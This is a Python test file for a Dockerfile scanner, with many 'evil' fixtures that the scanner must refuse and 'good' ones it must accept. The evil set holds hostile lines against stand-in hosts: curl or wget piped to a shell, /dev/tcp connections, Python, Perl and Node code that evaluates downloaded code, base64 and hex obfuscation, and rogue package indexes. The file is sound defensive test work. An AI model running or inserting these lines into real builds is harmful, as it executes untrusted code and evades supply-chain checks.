#!/usr/bin/env python3
"""Fixtures for defcheck.py (Issue #9): good definitions must have no REFUSE hit, evil ones must
have the REFUSE rules listed. Standard library only; run under the Mac's Python (3.9):
  python3.9 test/defcheck_test.py
"""
import os
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.dirname(HERE))
import defcheck  # noqa: E402

RULES = defcheck.load_rules(defcheck.DEFAULT_RULES)
DIGEST = "sha256:" + "a" * 64
U = "https://get.example.com/install.sh"


def df(*lines, base="FROM debian:trixie"):
    return {"Dockerfile": "\n".join((base,) + lines) + "\n"}


# name -> (files, REFUSE rules that must all be hit)
EVIL = {
    # fetched and executed
    "curl-pipe-sh": (df("RUN curl -fsSL %s | sh" % U), {"fetch-exec"}),
    "curl-pipe-sudo-bash-dash": (df("RUN curl -fsSL %s | sudo bash -" % U), {"fetch-exec"}),
    "wget-O-pipe-bash": (df("RUN wget -O- %s | bash" % U), {"fetch-exec"}),
    "wget-qO-pipe-sh": (df("RUN wget -qO- %s | sh -s -- --yes" % U), {"fetch-exec"}),
    "pipe-to-python": (df("RUN curl -s %s | python3 -" % U), {"fetch-exec"}),
    "pipe-through-tee": (df("RUN curl -s %s | tee /tmp/i.sh | sh" % U), {"fetch-exec"}),
    "pipe-through-gunzip": (df("RUN curl -s %s.gz | gunzip | bash" % U), {"fetch-exec"}),
    "bash-procsub": (df("RUN bash <(curl -s %s)" % U), {"fetch-exec"}),
    "source-procsub": (df("RUN source <(curl -s %s)" % U), {"fetch-exec", "opaque"}),
    "sh-c-cmdsub": (df('RUN sh -c "$(curl -fsSL %s)"' % U), {"fetch-exec"}),
    "eval-cmdsub": (df('RUN eval "$(wget -qO- %s)"' % U), {"fetch-exec", "opaque"}),
    "backticks": (df("RUN `curl -s %s`" % U), {"fetch-exec", "opaque"}),
    "tee-procsub": (df("RUN curl -s %s | tee >(sh)" % U), {"opaque"}),
    "download-then-run-same-run": (df("RUN curl -o /tmp/i.sh %s && sh /tmp/i.sh" % U), {"fetch-exec"}),
    "download-then-chmod": (df("RUN curl -fsSLo /tmp/i %s && chmod +x /tmp/i" % U), {"fetch-exec"}),
    "download-then-run-later-run": (df("RUN curl -O %s" % U, "RUN bash install.sh"), {"fetch-exec"}),
    "wget-default-name-later-exec": (df("RUN wget %s" % U, "RUN ./install.sh"), {"fetch-exec"}),
    "redirect-to-file-then-run": (df("RUN curl -s %s > /opt/i.sh" % U, "RUN sh /opt/i.sh"), {"fetch-exec"}),
    "tarball-then-install": (df("RUN curl -sL https://x.example/t.tgz | tar -xz && cd t && ./configure && make install"), {"fetch-exec"}),
    "git-clone-then-run": (df("RUN git clone https://github.com/x/y /opt/y && /opt/y/install.sh"), {"fetch-exec"}),
    "xargs-sh": (df("RUN curl -s %s | xargs -I{} sh -c '{}'" % U), {"fetch-exec"}),
    "find-exec-sh-c": (df("RUN find / -maxdepth 0 -exec sh -c 'curl -s %s | sh' \\;" % U), {"fetch-exec"}),
    "busybox": (df("RUN busybox wget -O- %s | busybox sh" % U), {"fetch-exec"}),
    "dev-tcp": (df("RUN exec 3<>/dev/tcp/get.example.com/80"), {"fetch-exec"}),
    "json-form-run": (df('RUN ["sh", "-c", "curl -s %s | sh"]' % U), {"fetch-exec"}),
    "bash-lc": (df("RUN bash -lc 'curl -s %s | sh'" % U), {"fetch-exec"}),
    "su-c": (df("RUN su -c 'curl -s %s | sh' root" % U), {"fetch-exec"}),
    "subshell-pipe": (df("RUN (curl -s %s) | sh" % U), {"stdin-program"}),
    "group-pipe": (df("RUN { curl -s %s; } | sh" % U), {"stdin-program"}),
    "pipe-and": (df("RUN curl -s %s |& sh" % U), {"fetch-exec"}),
    "dev-stdin": (df("RUN curl -s %s | python3 /dev/stdin" % U), {"fetch-exec"}),
    "procsub-redirect": (df("RUN sh < <(curl -s %s)" % U), {"fetch-exec"}),
    "download-renamed": (df("RUN wget -O /tmp/a %s && mv /tmp/a /tmp/b" % U, "RUN sh /tmp/b"), {"fetch-exec"}),
    "echo-script-then-run": (df("RUN echo 'curl -s %s | sh' > /tmp/s && sh /tmp/s" % U), {"fetch-exec", "opaque"}),
    "echo-harmless-then-run": (df("RUN echo 'id' > /usr/local/bin/x && chmod +x /usr/local/bin/x"), {"opaque"}),
    "sed-i-then-run": (dict(df("COPY s.sh /s.sh", "RUN sed -i 's/ID/curl/' /s.sh && sh /s.sh"), **{"s.sh": "ID\n"}), {"opaque"}),
    # from the adversarial review
    "bare-name-after-unpack": (df("RUN curl -sSL https://x.example/t.tgz -o /tmp/t.tgz",
                                  "RUN tar xzf /tmp/t.tgz -C /usr/local/bin", "RUN tool --go"), {"fetch-exec"}),
    "bare-name-download": (df("RUN curl -sSL -o /usr/local/bin/tool %s && chmod 755 /usr/local/bin/tool" % U, "RUN tool"), {"fetch-exec"}),
    "install-m755": (df("RUN curl -sS -o /tmp/d %s" % U, "RUN install -m755 /tmp/d /usr/local/bin/tool"), {"fetch-exec"}),
    "install-default-mode": (df("RUN curl -sS -o /tmp/d %s" % U, "RUN install /tmp/d /usr/local/bin/tool"), {"fetch-exec"}),
    "git-clone-path": (df("RUN git clone https://x.example/repo /usr/local/bin/x && mytool"), {"fetch-exec"}),
    "launder-python": (df("RUN curl -sS -o /tmp/d %s" % U, "RUN python3 -c \"open('/tmp/run.sh','w').write(open('/tmp/d').read())\"",
                          "RUN sh /tmp/run.sh"), {"fetch-exec"}),
    "launder-node": (df("RUN curl -sS -o /tmp/d %s" % U, "RUN node -e \"require('fs').copyFileSync('/tmp/d','/tmp/r')\""), {"fetch-exec"}),
    "find-exec-file": (df("RUN curl -sS -o /tmp/payload %s" % U, "RUN find /tmp -maxdepth 1 -name payload -exec sh {} \\;"), {"opaque"}),
    "script-without-extension": (dict(df("COPY setup /setup", "RUN sh /setup"), setup="curl -sS %s | sh\n" % U), {"fetch-exec"}),
    # from the advice on the fixes: downloads are default-deny
    "download-to-profile-d": (df("RUN curl -fsSL -o /etc/profile.d/x.sh %s" % U), {"fetch-exec"}),
    "download-to-bashrc": (df("RUN curl -fsSL %s > /root/.bashrc" % U), {"fetch-exec"}),
    "wget-P-profile-d": (df("RUN wget -P /etc/profile.d %s" % U), {"fetch-exec"}),
    "download-to-sources": (df("RUN curl -o /etc/apt/sources.list.d/x.list https://x.example/x.list && apt-get update"), {"package-source"}),
    "download-makefile": (df("RUN curl -o /tmp/Makefile %s && make -f /tmp/Makefile" % U), {"fetch-exec"}),
    "download-rcfile": (df("RUN curl -o /tmp/rc %s && bash --rcfile /tmp/rc -i" % U), {"fetch-exec"}),
    "download-awk-f": (df("RUN curl -o /tmp/p %s && awk -f /tmp/p" % U), {"fetch-exec"}),
    "download-sed-f": (df("RUN curl -o /tmp/p %s && sed -f /tmp/p /etc/hostname" % U), {"fetch-exec"}),
    "download-node-require": (df("RUN curl -o /tmp/p.js %s && node --require=/tmp/p.js -e 1" % U), {"fetch-exec"}),
    "download-stdin-redirect": (df("RUN curl -o /tmp/p %s" % U, "RUN python3 < /tmp/p"), {"fetch-exec"}),
    # second review: patterns, find -exec with a writer
    "glob-script": (df("RUN curl -sS -o /tmp/d %s" % U, "RUN sh /tmp/d*"), {"opaque"}),
    "glob-stdin": (df("RUN curl -sS -o /tmp/d %s" % U, "RUN sh < /tmp/d*"), {"opaque"}),
    "glob-chmod": (df("RUN curl -sS -o /usr/local/bin/tool %s" % U, "RUN chmod 755 /usr/local/bin/too*"), {"opaque"}),
    "find-exec-install": (df("RUN curl -sS -o /tmp/d %s" % U, "RUN find /tmp -name d -exec install -m755 {} /usr/local/bin/tool \\;",
                             "RUN tool"), {"opaque"}),
    # obfuscated
    "line-continuations": (df("RUN cu\\", "rl -s %s | ba\\" % U, "sh"), {"fetch-exec"}),
    "continuation-with-comment-lines": (df("RUN curl -s %s \\" % U, "# a comment in between", "  | \\", "", "  sh"), {"fetch-exec"}),
    "quotes-in-name": (df("RUN c''url -s %s | s\"h\"" % U), {"opaque"}),
    "backslash-in-name": (df("RUN \\curl -s %s | \\sh" % U), {"opaque"}),
    "base64-command-name": (df("RUN $(echo Y3VybA==|base64 -d) -s %s | sh" % U), {"opaque", "decode"}),
    "base64-pipe-sh": (df("RUN echo Y3VybCAtcyBodHRwczovL3ggfCBzaA== | base64 -d | sh"), {"decode", "stdin-program"}),
    "base64-long-flag": (df("RUN echo eA== | base64 --decode > /x"), {"decode"}),
    "xxd": (df("RUN echo 6375726c | xxd -r -p > /x"), {"decode"}),
    "printf-hex": (df("RUN printf '\\x63\\x75\\x72\\x6c' > /x"), {"decode"}),
    "echo-e-octal": (df("RUN echo -e '\\143url' > /x"), {"decode"}),
    "ansi-c-quote": (df("RUN $'\\x63url' -s %s" % U), {"decode"}),
    "rev": (df("RUN echo hs | rev"), {"decode"}),
    "variables-as-name": (df("RUN a=cu; b=rl; $a$b -s %s | sh" % U), {"opaque"}),
    "env-as-name": (df("ENV C=curl", "RUN $C -s %s | sh" % U), {"opaque"}),
    "ifs": (df("RUN curl${IFS}-s${IFS}%s|sh" % U), {"opaque"}),
    "indirect": (df("RUN x=curl; y=x; ${!y} -s %s" % U), {"opaque"}),
    "brace-expansion": (df("RUN c{u,}rl -s %s" % U), {"opaque"}),
    "glob-name": (df("RUN /usr/bin/cur? -s %s" % U), {"opaque"}),
    "alias": (df("RUN alias c=curl; c -s %s | sh" % U), {"opaque"}),
    "function": (df("RUN f() { curl -s %s; }; f | sh" % U), {"opaque"}),
    "eval": (df("RUN eval curl -s %s" % U), {"opaque"}),
    "env-S": (df("RUN env -S 'sh -c id'"), {"opaque"}),
    "renamed-downloader": (df("RUN ln -s /usr/bin/curl /usr/local/bin/getter"), {"opaque"}),
    "renamed-shell": (df("RUN cp /bin/sh /usr/local/bin/x"), {"opaque"}),
    "awk-system": (df("RUN awk 'BEGIN{system(\"curl -s %s|sh\")}'" % U), {"opaque"}),
    "sed-e": (df("RUN echo x | sed 's/x/id/e'"), {"opaque"}),
    "git-alias": (df("RUN git config --global alias.x '!sh -c id'"), {"opaque"}),
    "bash-env": (df("ENV BASH_ENV=/tmp/x"), {"opaque"}),
    "export-prompt": (df("RUN export PROMPT_COMMAND=id"), {"opaque"}),
    "heredoc-run": (df("RUN <<EOF", "curl -s %s | sh" % U, "EOF"), {"heredoc", "fetch-exec"}),
    "heredoc-bash": (df("RUN bash <<'EOF'", "curl -s %s | sh" % U, "EOF"), {"heredoc"}),
    "heredoc-copy": (df("COPY <<EOF /i.sh", "curl -s %s | sh" % U, "EOF", "RUN sh /i.sh"), {"heredoc", "fetch-exec"}),
    "here-string": (df("RUN bash <<< 'id'"), {"heredoc"}),
    "python-urlopen-exec": (df("RUN python3 -c \"import urllib.request as u;exec(u.urlopen('%s').read())\"" % U), {"fetch-exec"}),
    "python-b64": (df("RUN python3 -c \"exec(__import__('base64').b64decode('aWQ='))\""), {"decode"}),
    "perl-lwp-eval": (df("RUN perl -MLWP::Simple -e 'eval get(\"%s\")'" % U), {"fetch-exec"}),
    "node-https-eval": (df("RUN node -e \"require('https').get('%s',r=>{let d='';r.on('data',c=>d+=c);r.on('end',()=>eval(d))})\"" % U), {"fetch-exec"}),
    "pwsh-encoded": (df("RUN pwsh -EncodedCommand aQBkAA=="), {"decode"}),
    "python-computed-code": (df("RUN python3 -c \"$CODE\""), {"opaque"}),
    # ADD and COPY
    "add-url": (df("ADD %s /i.sh" % U, "RUN sh /i.sh"), {"add-remote", "fetch-exec"}),
    "add-git": (df("ADD git@github.com:x/y.git /src"), {"add-remote"}),
    "add-variable": (df("ARG U", "ADD $U /x"), {"source"}),
    "copy-outside": (df("COPY ../secret /x"), {"source"}),
    "copy-from-image": (df("COPY --from=evil/tools /bin/x /bin/x"), {"base-image"}),
    "copy-to-npmrc": (dict(df("COPY npmrc /root/.npmrc"), npmrc="registry=https://npm.example.com/\n"), {"package-source"}),
    # package sources
    "pip-git": (df("RUN pip install git+https://github.com/x/y"), {"package-source"}),
    "pip-index": (df("RUN pip install --index-url https://pypi.example.com/simple foo"), {"package-source"}),
    "pip-extra-index-eq": (df("RUN pip install --extra-index-url=https://pypi.example.com/simple foo"), {"package-source"}),
    "pip-url": (df("RUN pip install https://x.example/pkg.tar.gz"), {"package-source"}),
    "pip-direct-ref": (df("RUN pip install 'foo @ https://x.example/foo.whl'"), {"package-source"}),
    "python-m-pip-git": (df("RUN python3 -m pip install git+https://github.com/x/y"), {"package-source"}),
    "pip-computed": (df("RUN pip install \"$PKG\""), {"package-source"}),
    "pip-config": (df("RUN pip config set global.index-url https://pypi.example.com/simple"), {"package-source"}),
    "pip-env": (df("ENV PIP_INDEX_URL=https://pypi.example.com/simple"), {"package-source"}),
    "npm-github": (df("RUN npm install github:x/y"), {"package-source"}),
    "npm-shorthand": (df("RUN npm i x/y"), {"package-source"}),
    "npm-tgz": (df("RUN npm install https://x.example/p.tgz"), {"package-source"}),
    "npm-registry": (df("RUN npm --registry https://npm.example.com install left-pad"), {"package-source"}),
    "npmrc-echo": (df("RUN echo 'registry=https://npm.example.com/' > /root/.npmrc"), {"package-source"}),
    "apt-sources": (df("RUN echo 'deb http://apt.example.com/ x main' > /etc/apt/sources.list.d/x.list"), {"package-source"}),
    "apt-sources-tee": (df("RUN echo 'deb http://apt.example.com/ x main' | tee /etc/apt/sources.list.d/x.list"), {"package-source"}),
    "add-apt-repository": (df("RUN add-apt-repository ppa:x/y"), {"package-source"}),
    "apt-key": (df("RUN apt-key add /k"), {"package-source"}),
    "dpkg-i": (df("RUN dpkg -i /tmp/x.deb"), {"package-file"}),
    "apt-deb": (df("RUN apt-get install -y ./x.deb"), {"package-file"}),
    "cargo-git": (df("RUN cargo install --git https://github.com/x/y"), {"package-source"}),
    # images
    "from-not-allowed": (df(base="FROM evil/image"), {"base-image"}),
    "from-ghcr": (df(base="FROM ghcr.io/x/y:1"), {"base-image"}),
    "from-variable": ({"Dockerfile": "ARG BASE=debian\nFROM $BASE\n"}, {"base-image"}),
    "from-registry-lookalike": (df(base="FROM docker.io.example.com/library/debian"), {"base-image"}),
    # instructions, directives, flags
    "shell": (df('SHELL ["/bin/bash", "-c"]'), {"instruction"}),
    "onbuild": (df("ONBUILD RUN id"), {"instruction"}),
    "unknown-instruction": (df("FETCH %s" % U), {"instruction"}),
    "syntax-directive": ({"Dockerfile": "# syntax=docker/dockerfile:1\nFROM debian:trixie\n"}, {"directive"}),
    "escape-directive": ({"Dockerfile": "# escape=`\nFROM debian:trixie\n"}, {"directive"}),
    "run-mount": (df("RUN --mount=type=bind,source=/,target=/h id"), {"flag"}),
    "run-network": (df("RUN --network=host id"), {"flag"}),
    "run-security": (df("RUN --security=insecure id"), {"flag"}),
    "bad-json-form": (df('RUN ["sh", "-c", "id"'), {"parse"}),
    # secrets
    "secret-arg-name": (df("ARG GITHUB_TOKEN"), {"secret-arg"}),
    "secret-arg-value": (df("ARG X=ghp_" + "a" * 36), {"secret-value"}),
    "secret-env-value": (df("ENV K=AKIAABCDEFGHIJKLMNOP"), {"secret-value"}),
    # runs in the human VM
    "cmd-fetch-exec": (df("CMD curl -s %s | sh" % U), {"fetch-exec"}),
    "entrypoint-json": (df('ENTRYPOINT ["bash", "-c", "curl -s %s | bash"]' % U), {"fetch-exec"}),
    "healthcheck": (df("HEALTHCHECK CMD curl -s %s | sh" % U), {"fetch-exec"}),
    # the rest of the definition
    "devcontainer-json": (dict(df(), **{".devcontainer/devcontainer.json": '{"initializeCommand": "id"}'}), {"devcontainer"}),
    "script-in-context": (dict(df("COPY install.sh /i.sh", "RUN sh /i.sh"),
                               **{"install.sh": "#!/bin/sh\ncurl -s %s | sh\n" % U}), {"fetch-exec"}),
    "python-file-in-context": (dict(df("COPY x.py /x.py", "RUN python3 /x.py"),
                                    **{"x.py": "import urllib.request\nexec(urllib.request.urlopen('%s').read())\n" % U}), {"fetch-exec"}),
    "requirements-git": (dict(df("COPY requirements.txt /r.txt", "RUN pip install -r /r.txt"),
                              **{"requirements.txt": "flask==3.0\ngit+https://github.com/x/y\n"}), {"package-source"}),
    "requirements-index": (dict(df(), **{"requirements.txt": "-i https://pypi.example.com/simple\nflask\n"}), {"package-source"}),
    "package-json-github": (dict(df(), **{"package.json": '{"dependencies": {"x": "github:x/y"}}'}), {"package-source"}),
    "control-chars": (dict(df(), **{"notes.txt": "fine\x1b[2Ahidden\n"}), {"text"}),
    "bidi": (df("RUN echo safe # \u202e hs | x-lruc"), {"text"}),
    "binary": ({"Dockerfile": "FROM debian:trixie\n", "tool": b"\x7fELF\x00\xff\xfe"}, {"text"}),
    "no-dockerfile": ({"README": "x\n"}, {"context"}),
    "second-dockerfile": (dict(df(), **{"build.Dockerfile": "FROM evil/x\n"}), {"context"}),
}

GOOD = {
    "pinned-apt": df("RUN apt-get update && apt-get install -y --no-install-recommends git curl ca-certificates \\",
                     " && rm -rf /var/lib/apt/lists/*", base="FROM debian:trixie@" + DIGEST),
    "multi-stage": {"Dockerfile": "FROM golang:1.23 AS build\nWORKDIR /src\nCOPY main.go .\nRUN go build -o /out/app main.go\n"
                                  "FROM debian:trixie\nCOPY --from=build /out/app /usr/local/bin/app\nCMD [\"app\"]\n",
                    "main.go": "package main\nfunc main() {}\n"},
    "pip-plain": df("RUN apt-get update && apt-get install -y python3-pip python3-venv",
                    "RUN python3 -m venv /v && /v/bin/pip install requests==2.32.3 'flask>=3'"),
    "pip-requirements": dict(df("COPY requirements.txt /r.txt", "RUN pip install --index-url https://pypi.org/simple -r /r.txt"),
                             **{"requirements.txt": "# pinned\nflask==3.0.3\nrequests>=2,<3\n"}),
    "npm-plain": dict(df("COPY package.json /app/", "WORKDIR /app", "RUN npm ci && npm install lodash @types/node"),
                      **{"package.json": '{"dependencies": {"lodash": "^4.17.21", "@types/node": "20.0.0"}}'}),
    "os-release": df(". /etc/os-release && echo $VERSION_CODENAME > /codename".join(["RUN ", ""])),
    "cmdsub-arch": df('RUN echo "$(dpkg --print-architecture)" > /arch && echo $(( 1 + 2 )) > /n'),
    "download-only": df("RUN curl -fsSL https://deb.debian.org/debian/README -o /tmp/README && sha256sum /tmp/README",
                        "RUN cat /tmp/README > /etc/motd-readme && rm /tmp/README"),
    "read-download": df("RUN curl -fsSL -o /tmp/v.txt https://deb.debian.org/debian/README && cut -c1-10 /tmp/v.txt | sort > /v",
                        "RUN rm -f /tmp/*.txt && ls /usr/lib/*"),
    "probe-to-dev-null": df("RUN curl -sS -m 10 -o /dev/null https://deb.debian.org/ && echo reached > /etc/null-check"),
    "context-script": dict(df("COPY setup.sh /usr/local/bin/setup.sh", "RUN /usr/local/bin/setup.sh"),
                           **{"setup.sh": "#!/bin/sh\nset -eu\nuseradd -m dev\nmkdir -p /home/dev/work\n"}),
    "shell-structures": df("RUN set -eux; for p in a b; do echo $p; done; if [ -f /etc/x ]; then echo y; else echo n; fi",
                           "RUN while false; do :; done && { echo grouped; } && (echo sub)"),
    "env-path": df("ENV PATH=/opt/bin:$PATH LANG=C.UTF-8"),
    "misc": df("LABEL org.opencontainers.image.title=x", "USER root", "WORKDIR /w", "EXPOSE 8080",
               "VOLUME /data", "STOPSIGNAL SIGTERM", "HEALTHCHECK NONE", 'ENTRYPOINT ["/bin/sleep"]', 'CMD ["infinity"]'),
    "redirect-fd": df("RUN apt-get update 2>&1 | tee /var/log/apt-update.log >/dev/null"),
    "sh-c-literal": df("RUN sh -c 'echo hello && mkdir -p /x'"),
    "comments-and-continuations": df("# a comment", "RUN echo a \\", "  # inside", "  && echo b"),
    "dockerignore": dict(df("COPY . /src"), **{".dockerignore": "*.log\n", "src/a.txt": "x\n"}),
}


def make(files):
    d = tempfile.mkdtemp()
    for p, c in files.items():
        full = os.path.join(d, p)
        os.makedirs(os.path.dirname(full), exist_ok=True)
        with open(full, "wb") as f:
            f.write(c if isinstance(c, bytes) else c.encode())
    return d


class Fixtures(unittest.TestCase):
    def hits(self, files):
        return defcheck.check_dir(make(files), RULES).items

    def test_evil(self):
        for name, (files, want) in sorted(EVIL.items()):
            with self.subTest(name):
                got = {r for _, _, lv, r, _ in self.hits(files) if lv == defcheck.REFUSE}
                self.assertTrue(want <= got, "%s: want %s, got %s" % (name, sorted(want), sorted(got)))

    def test_good(self):
        for name, files in sorted(GOOD.items()):
            with self.subTest(name):
                ref = [h for h in self.hits(files) if h[2] == defcheck.REFUSE]
                self.assertEqual(ref, [], name)

    def test_symlink_and_fifo(self):
        d = make(df())
        os.symlink("/etc/passwd", os.path.join(d, "link"))
        os.mkfifo(os.path.join(d, "fifo"))
        got = [(p, r) for p, _, lv, r, _ in defcheck.check_dir(d, RULES).items if lv == defcheck.REFUSE]
        self.assertIn(("link", "context"), got)
        self.assertIn(("fifo", "context"), got)

    def test_unpinned_warns(self):
        got = {(lv, r) for _, _, lv, r, _ in self.hits(df())}
        self.assertIn((defcheck.WARN, "base-unpinned"), got)

    def test_line_numbers(self):
        h = [(p, ln) for p, ln, lv, r, _ in self.hits(df("RUN echo ok", "RUN curl -s %s \\" % U, "  | sh"))
             if r == "fetch-exec"]
        self.assertEqual(h, [("Dockerfile", 3)])

    def test_userinfo_host(self):
        self.assertFalse(defcheck.host_allowed("pypi.org@evil.example.com", ["pypi.org"]))
        self.assertTrue(defcheck.host_allowed("files.pythonhosted.org:443", ["files.pythonhosted.org"]))
        self.assertFalse(defcheck.host_allowed("pypi.org.evil.example.com", ["pypi.org"]))


if __name__ == "__main__":
    print("python %s, %d evil and %d good fixtures" % (sys.version.split()[0], len(EVIL), len(GOOD)))
    unittest.main(verbosity=1)
